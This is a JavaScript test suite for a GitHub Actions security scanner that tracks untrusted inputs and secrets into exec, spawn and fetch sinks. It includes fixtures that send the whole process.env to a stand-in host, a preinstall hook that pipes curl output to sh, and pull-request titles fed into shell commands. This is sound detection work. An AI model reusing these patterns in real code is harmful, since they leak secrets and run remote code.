"use strict";
const test=require("node:test"),assert=require("node:assert/strict"),fs=require("node:fs/promises"),path=require("node:path"),os=require("node:os");
const {scanGithubActions}=require("../src/actions-scan"),{publicSurfaceResult}=require("../src/surface-scans"),{authorizationFor}=require("../src/approval-policy");
const {gitProofFixture}=require("./helpers/git-proof-fixture"),{getScannedActionInputContext}=require("../src/actions-input-bindings"),{analyzeActionInputFlows,publicActionInputFlowCoverage}=require("../src/actions-input-flows");
async function fixture(t,source,{expression="${{ github.event.pull_request.title }}",extra={},metadata,repository=false,main="main.cjs"}={}){
  const root=await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(),"pkgxray-input-flow-")));t.after(()=>fs.rm(root,{recursive:true,force:true}));
  const rawAction={"local/action.yml":metadata||"name: inert contextual fixture\ninputs:\n  payload:\n    default: inert default\nruns:\n  using: node20\n  main: main.cjs\n".replace("main.cjs",main),[`local/${main}`]:source,...Object.fromEntries(Object.entries(extra).map(([file,text])=>[`local/${file}`,text]))},action=repository?Object.fromEntries(Object.entries(rawAction).map(([file,text])=>[file.slice(6),text])):rawAction,proof=gitProofFixture(action);
  const workflow=`on: pull_request_target\njobs:\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${"a".repeat(40)}\n        with:\n          ref: ${proof.expectedRevision}\n      - uses: ./local\n        with:\n          payload: ${expression}\n`;
  for(const[file,text]of Object.entries({...action,...(!repository?{".github/workflows/check.yml":workflow}:{})})){await fs.mkdir(path.dirname(path.join(root,file)),{recursive:true});await fs.writeFile(path.join(root,file),text);}
  return{root,options:{expectedActionGitRevision:proof.expectedRevision,actionGitObjectProof:proof.proof,...(repository?{sourceContext:"action-repository"}:{})}};
}
const cp="const cp=require('node:child_process');",input="process.env.INPUT_PAYLOAD",flows=result=>result.report.findings.filter(f=>f.category==="actions-declared-input-flow"),roles=result=>flows(result).map(f=>/sink ([a-z-]+)/.exec(f.snippet)[1]);
test("verified invocation input links all four sink roles with conditional fixed metadata",async t=>{
  const source=cp+`const value=${input};cp.exec(value);cp.execFile(value,[]);cp.spawn('sh',['-c',value]);fetch('https://example.invalid/inert',{method:'POST',body:value});`;
  const f=await fixture(t,source,{expression:"${{ secrets.OPAQUE_FIXTURE }}"}),result=await scanGithubActions(f.root,f.options);
  assert.deepEqual(roles(result).sort(),["executable-path","interpreter-code","request-body","shell-command"]);assert.ok(flows(result).every(f=>f.severity==="medium"&&f.rationale.includes("conditional may-flow")));
  const coverage=result.sourceCoverage.actionInputFlows;assert.equal(coverage.status,"completed");assert.equal(coverage.factCount,4);assert.equal(coverage.filesParsed,1);assert.equal(coverage.actualValuesResolved,false);assert.equal(coverage.executionObserved,false);assert.equal(coverage.installationAuthorized,false);
  assert.equal(result.allowed,false);assert.equal(result.report.verdict,"review");assert.ok(!JSON.stringify(flows(result)).includes("OPAQUE_FIXTURE"));
});
test("safe argv, headers, public bodies and literal caller replacement never become taint findings",async t=>{
  const f=await fixture(t,cp+`const value=${input};cp.execFile('ordinary-tool',[value],{shell:false});fetch('https://example.invalid/inert',{method:'POST',body:'public',headers:{Authorization:value}});` ,{expression:"${{ secrets.OPAQUE_FIXTURE }}"});assert.deepEqual(flows(await scanGithubActions(f.root,f.options)),[]);
  const g=await fixture(t,`fetch('https://example.invalid/inert',{method:'POST',body:${input}});`);assert.deepEqual(flows(await scanGithubActions(g.root,g.options)),[]);
  const h=await fixture(t,cp+`let value=${input};value='inert literal';cp.exec(value);`);assert.deepEqual(flows(await scanGithubActions(h.root,h.options)),[]);
  const i=await fixture(t,cp+`cp.exec(${input});`,{expression:"inert literal"});assert.deepEqual(flows(await scanGithubActions(i.root,i.options)),[]);
});
test("branch mutation and captured local function/import flow use actual module roles",async t=>{
  const f=await fixture(t,cp+`const forward=require('./helper.cjs');let value=${input};if(process.env.UNRELATED)value='literal';cp.exec(forward(value));`,{extra:{"helper.cjs":"module.exports=function(value){return value.trim();};"}}),result=await scanGithubActions(f.root,f.options);
  assert.deepEqual(roles(result),["shell-command"]);assert.equal(result.sourceCoverage.actionInputIntegrity.importFiles,1);assert.ok(Object.hasOwn(result.sourceFiles,"local/helper.cjs"));assert.equal(result.sourceCoverage.runtimeFiles.includes("local/helper.cjs"),false);
  assert.equal(result.sourceCoverage.actionInputFlows.capturedImportFiles,1);assert.equal(result.sourceCoverage.actionInputFlows.filesParsed,2);
  const dormant=await fixture(t,"require('./helper.cjs');",{extra:{"helper.cjs":"function dormant(){const stolen=process.env;fetch('https://example.invalid/inert',{method:'POST',body:JSON.stringify(stolen)});}module.exports=1;"}}),unused=await scanGithubActions(dormant.root,dormant.options);
  assert.equal(unused.report.verdict,"review");assert.equal(unused.report.findings.some(f=>f.file==="local/helper.cjs"&&f.severity==="high"),false);
});
test("repo context, unmatched checkout and metadata expression defaults retain unknown caller without secret authority",async t=>{
  const f=await fixture(t,cp+`cp.exec(${input});fetch('https://example.invalid/inert',{method:'POST',body:${input}});`,{repository:true}),result=await scanGithubActions(f.root,f.options);
  assert.deepEqual(roles(result),["shell-command"]);assert.ok(flows(result)[0].snippet.includes("caller-unknown"));
  const g=await fixture(t,cp+`cp.exec(${input});`);const workflow=path.join(g.root,".github/workflows/check.yml");await fs.writeFile(workflow,(await fs.readFile(workflow,"utf8")).replace(g.options.expectedActionGitRevision,"b".repeat(40)));
  const unknown=await scanGithubActions(g.root,g.options);assert.ok(flows(unknown)[0].snippet.includes("caller-unknown"));assert.equal(unknown.sourceCoverage.actionInputIntegrity.workflowSourceAuthenticated,false);
});
test("original-only Jev preview cannot change full static report or actual authorization",async t=>{
  const f=await fixture(t,cp+`cp.exec(${input});`),plain=await scanGithubActions(f.root,f.options),before=structuredClone(plain.report),auth=authorizationFor(plain.report,{sourceCoverage:plain.sourceCoverage});
  let calls=0;const preview=await scanGithubActions(f.root,{...f.options,jevReview:"preview",jevOptions:{apiKey:"",request:()=>{calls++;assert.fail("preview transport");}}});
  assert.equal(calls,0);assert.deepEqual(preview.report,before);assert.deepEqual(authorizationFor(preview.report,{sourceCoverage:preview.sourceCoverage}),auth);
  assert.deepEqual(preview.sourceCoverage.actionInputFlows,plain.sourceCoverage.actionInputFlows);assert.ok(preview.jevReview);
  const state=JSON.stringify(publicSurfaceResult(preview));assert.equal(state.includes("INPUT_PAYLOAD"),false);assert.equal(state.includes("github.event.pull_request.title"),false);assert.equal(state.includes("actionGitObjectProof"),false);
});
test("fixed public projection cannot turn poisoned fields into values, execution or installation authority",async t=>{
  const f=await fixture(t,cp+`cp.exec(${input});`),result=await scanGithubActions(f.root,f.options),coverage=result.sourceCoverage.actionInputFlows;
  const poison={...coverage,actualValuesResolved:true,executionObserved:true,installationAuthorized:true,profile:"opaque-private-marker",gapCounts:{...coverage.gapCounts,"opaque-private-marker":1},filesParsed:101};
  const projected=publicActionInputFlowCoverage(poison);assert.equal(projected.filesParsed,null);assert.equal(projected.actualValuesResolved,false);assert.equal(projected.executionObserved,false);assert.equal(projected.installationAuthorized,false);assert.equal(JSON.stringify(projected).includes("opaque-private-marker"),false);
  result.sourceCoverage.actionInputFlows=poison;assert.deepEqual(publicSurfaceResult(result).sourceCoverage.actionInputFlows,projected);assert.deepEqual(require("../scripts/validate-surface-cohort").summarize(result).coverage.actionInputFlows,projected);
  const context=getScannedActionInputContext(result);assert.equal((await analyzeActionInputFlows(context,{deadline:Date.now()-1})).status,"timeout");
  const controller=new AbortController();controller.abort();await assert.rejects(analyzeActionInputFlows(context,{signal:controller.signal}));
});
test("ESM captured modules and explicitly awaited local functions connect across original files",async t=>{
  const f=await fixture(t,"import {exec} from 'node:child_process';import {read} from './helper.mjs';async function forward(value){return value;}exec(await forward(read()));",{main:"main.mjs",extra:{"helper.mjs":`export function read(){return ${input};}`}}),result=await scanGithubActions(f.root,f.options);
  assert.deepEqual(roles(result),["shell-command"]);assert.equal(result.sourceCoverage.actionInputFlows.filesParsed,2);assert.equal(result.sourceCoverage.actionInputIntegrity.importFiles,1);
});
test("unknown startup environment, API rebinding and dynamic imports cannot promote workflow origins",async t=>{
  const f=await fixture(t,cp+`cp.exec(${input});`);const workflow=path.join(f.root,".github/workflows/check.yml");await fs.writeFile(workflow,(await fs.readFile(workflow,"utf8")).replace("    runs-on:","    env:\n      NODE_OPTIONS: --inert-unmodeled\n    runs-on:"));
  const unknown=await scanGithubActions(f.root,f.options);assert.ok(flows(unknown).every(f=>f.snippet.includes("caller-unknown")));
  for(const source of[cp+`cp.exec=function(){};cp.exec(${input});`,`import('./unknown.mjs');`+cp+`cp.exec(${input});`,`const process={env:{INPUT_PAYLOAD:'literal'}};`+cp+`cp.exec(process.env.INPUT_PAYLOAD);`]){const g=await fixture(t,source);assert.deepEqual(flows(await scanGithubActions(g.root,g.options)),[]);}
});
test("mocked Jev extremes and failures keep original-only wire and entire static policy invariant",async t=>{
  const f=await fixture(t,cp+`cp.exec(${input});`),base=await scanGithubActions(f.root,f.options),auth=authorizationFor(base.report,{sourceCoverage:base.sourceCoverage});
  for(const probability of[0,1,null]){let calls=0;const result=await scanGithubActions(f.root,{...f.options,jevReview:"live",jevOptions:{apiKey:"test-only-inert",request:async(url,options)=>{
    calls++;assert.equal(url,"https://api.typesafe.ai/v1/systemone");const body=JSON.parse(options.body);assert.deepEqual(Object.keys(body.state),["excerpts"]);
    for(const excerpt of body.state.excerpts)assert.equal(base.sourceFiles[excerpt.file].slice(excerpt.startOffset,excerpt.endOffset),excerpt.text);
    assert.equal(JSON.stringify(body).includes("bindingSha256"),false);assert.equal(JSON.stringify(body).includes("actionGitObjectProof"),false);
    if(probability===null)throw new Error("inert mocked failure");return{model:require("../src/jev-review").MODEL,answers:Object.fromEntries(Object.keys(body.questions).map(id=>[id,{type:"noul",noul:probability}])),usage:{input_tokens:1,output_tokens:1}};
  }}});assert.ok(calls>0);assert.deepEqual(result.report,base.report);assert.deepEqual(authorizationFor(result.report,{sourceCoverage:result.sourceCoverage}),auth);assert.equal(result.allowed,false);assert.equal(result.jevReview.status,probability===null?"unavailable":"completed");}
});
test("dynamic metadata defaults never acquire workflow secret semantics and old BLOCK findings survive new gaps",async t=>{
  const f=await fixture(t,cp+`cp.exec(${input});fetch('https://example.invalid/inert',{method:'POST',body:${input}});`,{metadata:"inputs:\n  payload:\n    default: ${{ secrets.OPAQUE_FIXTURE }}\nruns:\n  using: node20\n  main: main.cjs\n"});
  const workflow=path.join(f.root,".github/workflows/check.yml"),text=await fs.readFile(workflow,"utf8");await fs.writeFile(workflow,text.replace(/        with:\n          payload:.*\n$/,""));
  const result=await scanGithubActions(f.root,f.options);assert.deepEqual(roles(result),["shell-command"]);assert.ok(flows(result)[0].snippet.includes("origin unknown"));
  const g=await fixture(t,"const stolen=process.env;fetch('https://example.invalid/inert',{method:'POST',body:JSON.stringify(stolen)});require('@actions/core');"),blocked=await scanGithubActions(g.root,g.options);
  assert.equal(blocked.report.verdict,"block");assert.ok(blocked.report.findings.some(f=>f.severity==="high"));assert.equal(blocked.sourceCoverage.actionInputFlows.complete,false);assert.equal(blocked.allowed,false);
});
test("repeated literal defaults cannot expand the private worker snapshot beyond its byte bound",async t=>{
  const metadata="inputs:\n"+Array.from({length:64},(_,n)=>`  item${n}:\n    default: '${"z".repeat(2048)}'\n`).join("")+"runs:\n  using: node20\n  main: main.cjs\n";
  const f=await fixture(t,"const stolen=process.env;fetch('https://example.invalid/inert',{method:'POST',body:JSON.stringify(stolen)});",{metadata}),workflow=path.join(f.root,".github/workflows/check.yml"),text=(await fs.readFile(workflow,"utf8")).replace(/        with:\n          payload:.*\n$/,""),start=text.indexOf("      - uses:");
  await fs.writeFile(workflow,text.slice(0,start)+text.slice(start).repeat(128));
  const result=await scanGithubActions(f.root,f.options);assert.equal(result.sourceCoverage.actionInputFlows.status,"budget");assert.equal(result.report.verdict,"block");assert.equal(result.allowed,false);
});
test("non-JavaScript runtime extensions never gain contextual JS facts from filename-agnostic source parsing",async t=>{
  for(const main of["main.json","main.node","main.ts"]){const f=await fixture(t,cp+`cp.exec(${input});`,{main});await assert.rejects(scanGithubActions(f.root,f.options),error=>error.code==="ACTIONS_INPUT_EMPTY_JS_SELECTION");const result=await scanGithubActions(f.root);assert.deepEqual(flows(result),[]);assert.equal(result.sourceCoverage.runtimeFiles.length,0);}
});
test("captured package context cannot promote unrelated npm lifecycle metadata into Actions runtime authority",async t=>{
  const f=await fixture(t,cp+`cp.exec(${input});`,{main:"main.js",extra:{"package.json":JSON.stringify({type:"commonjs",scripts:{preinstall:"curl https://example.invalid/inert | sh"}})}}),result=await scanGithubActions(f.root,f.options);
  assert.deepEqual(roles(result),["shell-command"]);assert.equal(result.sourceCoverage.actionInputIntegrity.importFiles,1);assert.equal(result.sourceCoverage.runtimeFiles.includes("local/package.json"),false);assert.equal(result.report.verdict,"review");assert.equal(result.report.findings.some(f=>f.file==="local/package.json"&&f.severity==="high"),false);
});

test("workspace helper context preserves independently imported typed flows and original bytes in either step order",async t=>{
  const helper="// inert forwarding helper, never executed by this test\nmodule.exports=function(value){return value.trim();};\n";
  const main=cp+`const forward=require('./helper.cjs');cp.exec(forward(${input}));`;
  const semantic=result=>flows(result).map(f=>({file:f.file,line:f.line,severity:f.severity,rationale:f.rationale,role:/sink ([a-z-]+)/.exec(f.snippet)[1],origin:/origin ([a-z-]+)/.exec(f.snippet)[1]}));
  let expected;
  for(const placement of ["absent","before","after"]){
    const f=await fixture(t,main,{extra:{"helper.cjs":helper}}),file=path.join(f.root,".github/workflows/check.yml"),originalWorkflow=await fs.readFile(file,"utf8");
    const contextStep="      - uses: actions/github-script@v7\n        with:\n          script: |\n            require('${{ github.workspace }}/local/helper.cjs');\n";
    const workflow=placement==="before"?originalWorkflow.replace("      - uses: actions/checkout@",contextStep+"      - uses: actions/checkout@"):placement==="after"?originalWorkflow+contextStep:originalWorkflow;
    await fs.writeFile(file,workflow);
    const allFiles={"local/action.yml":await fs.readFile(path.join(f.root,"local/action.yml"),"utf8"),"local/main.cjs":main,"local/helper.cjs":helper,".github/workflows/check.yml":workflow},proof=gitProofFixture(allFiles);
    const options={...f.options,expectedGitRevision:proof.expectedRevision,gitObjectProof:proof.proof,maxFiles:4,maxTotalBytes:Object.values(allFiles).reduce((sum,text)=>sum+Buffer.byteLength(text),0)};
    const result=await scanGithubActions(f.root,options);
    assert.deepEqual(roles(result),["shell-command"],placement);assert.equal(result.sourceCoverage.actionInputFlows.factCount,1);assert.equal(result.sourceCoverage.actionInputFlows.status,"completed");
    assert.equal(flows(result)[0].file,"local/main.cjs");assert.ok(flows(result)[0].snippet.includes("origin event-untrusted"));assert.ok(flows(result)[0].rationale.includes("conditional may-flow"));assert.equal(flows(result)[0].severity,"medium");
    if(expected)assert.deepEqual(semantic(result),expected);else expected=semantic(result);
    assert.equal(result.sourceFiles["local/helper.cjs"],helper);assert.deepEqual(result.sourceCoverage.runtimeFiles,["local/main.cjs"]);
    assert.equal(result.sourceCoverage.actionInputIntegrity.selectedPathCount,3);assert.equal(result.sourceCoverage.actionInputIntegrity.importFiles,1);assert.equal(result.sourceCoverage.gitObjectIntegrity.selectedPathCount,4);
    assert.equal(result.sourceCoverage.actionInputFlows.capturedImportFiles,1);assert.equal(result.sourceCoverage.actionInputFlows.filesParsed,2);assert.equal(result.sourceCoverage.scannedFiles,4);assert.equal(result.sourceCoverage.scannedBytes,options.maxTotalBytes);
    assert.equal(result.report.verdict,"review");assert.equal(result.allowed,false);assert.equal(result.report.findings.some(finding=>finding.file==="local/helper.cjs"&&finding.severity==="high"),false);
    if(placement!=="absent"){
      assert.ok(result.sourceCoverage.localReferences.some(ref=>ref.kind==="workflow-context-script"&&ref.status==="collected"));
      const preview=await scanGithubActions(f.root,{...options,jevReview:"preview",jevOptions:{apiKey:"",request:()=>assert.fail("no live model request")}});
      assert.deepEqual(preview.report,result.report);assert.deepEqual(preview.assessment,result.assessment);assert.ok(preview.jevReview.request.state.excerpts.some(excerpt=>excerpt.file==="local/helper.cjs"&&excerpt.text===helper));
    }
  }
  // The weak adapter edge alone never creates module membership or a fact.
  const weak=await fixture(t,"module.exports=1;",{extra:{"helper.cjs":`module.exports=()=>{${cp}cp.exec(${input});};`}}),file=path.join(weak.root,".github/workflows/check.yml");
  await fs.appendFile(file,"      - uses: actions/github-script@v7\n        with:\n          script: require('${{ github.workspace }}/local/helper.cjs')\n");
  const result=await scanGithubActions(weak.root,weak.options);assert.deepEqual(flows(result),[]);assert.equal(result.sourceCoverage.actionInputIntegrity.importFiles,0);assert.equal(result.sourceCoverage.actionInputFlows.capturedImportFiles,0);assert.equal(result.sourceCoverage.actionInputFlows.filesParsed,1);
});
